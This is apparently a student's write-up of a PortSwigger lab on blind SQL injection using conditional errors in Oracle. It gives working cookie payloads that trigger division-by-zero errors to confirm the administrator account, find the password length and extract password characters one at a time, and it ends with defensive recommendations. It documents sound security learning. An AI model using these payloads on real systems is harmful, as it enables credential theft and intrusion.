# Blind SQL Injection — Conditional Errors

## 1. Lab Overview

- **Category:** Blind SQL Injection
- **Technique:** Conditional Errors
- **Platform:** PortSwigger Web Security Academy
- **Database:** Oracle
- **Injection Point:** `TrackingId` cookie
- **Tools:** Burp Suite Community Edition and Repeater
- **Status:** Completed

## 2. Objective

The objective of this lab was to identify a blind SQL injection vulnerability by triggering database errors when specific SQL conditions were true.

Instead of displaying database information directly, the application revealed information through differences in its responses.

## 3. Testing Methodology

1. Opened the PortSwigger lab in the browser.
2. Captured the HTTP request using Burp Suite.
3. Located the `TrackingId` cookie.
4. Sent the request to Burp Suite Repeater.
5. Modified the cookie value with Oracle SQL expressions.
6. Compared responses when conditions were true and false.
7. Used conditional errors to investigate the administrator account and password.

## 4. Payloads Used

### Basic Oracle query test

```sql
xyz'||(SELECT '' FROM dual)||'
```

This tested whether a subquery could be executed inside the injected expression.

### Condition that triggers an error

```sql
xyz'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'
```

### Condition that does not trigger an error

```sql
xyz'||(SELECT CASE WHEN (1=2) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'
```

The true condition attempts division by zero and triggers an error. The false condition returns an empty string instead.

## 5. Understanding the Payload

- `xyz` represents the original cookie value.
- `'` closes the original string.
- `||` concatenates SQL expressions in Oracle.
- `SELECT` executes a database query.
- `CASE WHEN` evaluates a condition.
- `1=1` is true.
- `1=2` is false.
- `TO_CHAR(1/0)` attempts division by zero and triggers an error.
- `FROM dual` uses Oracle's built-in one-row table.

## 6. Checking the Administrator Account

I used conditional SQL logic to investigate whether the administrator record existed.

```sql
xyz'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```

The result of the condition could be observed through the application's response.

## 7. Password Length Testing

I also used the `LENGTH()` function to test the administrator password length.

```sql
xyz'||(SELECT CASE WHEN LENGTH(password)>1 THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```

By changing the number in the condition, I could test different password lengths.

## 8. Character Extraction

To test individual password characters, I used Oracle's `SUBSTR()` function.

Example:

```sql
xyz'||(SELECT CASE WHEN SUBSTR(password,1,1)='p' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```

This checks whether the first character of the administrator password is `p`.

By changing the character position and candidate character, the same method can be used to investigate the remaining password.

## 9. Practical Observations

- True and false conditions produced different application responses.
- The division-by-zero expression triggered a database error.
- I observed differences between normal responses and error responses, including HTTP 200 and HTTP 500 responses.
- I identified the first administrator password character as `p`.
- The technique allowed database information to be investigated without displaying the password directly.

## 10. Result

**Status: Completed**

I completed the conditional-error SQL injection lab by using Oracle SQL expressions to trigger errors based on database conditions.

I used this technique to investigate the administrator account and test password characteristics.

## 11. Key Learning

- Understanding blind SQL injection through conditional errors.
- Using Oracle SQL concatenation and the `DUAL` table.
- Working with `CASE WHEN` conditions.
- Using division-by-zero errors as an indirect information channel.
- Testing password length and individual characters.
- Comparing HTTP responses during SQL injection testing.

## 12. Security Impact

Conditional-error SQL injection can expose database information even when the application does not directly display query results.

An attacker may use repeated conditions to investigate account information and sensitive database values.

## 13. Security Recommendations

- Use parameterized queries and prepared statements.
- Never concatenate untrusted input directly into SQL statements.
- Avoid exposing detailed database errors to users.
- Log database errors securely on the server.
- Apply least-privilege database permissions.

**Practice Environment:** PortSwigger Web Security Academy.
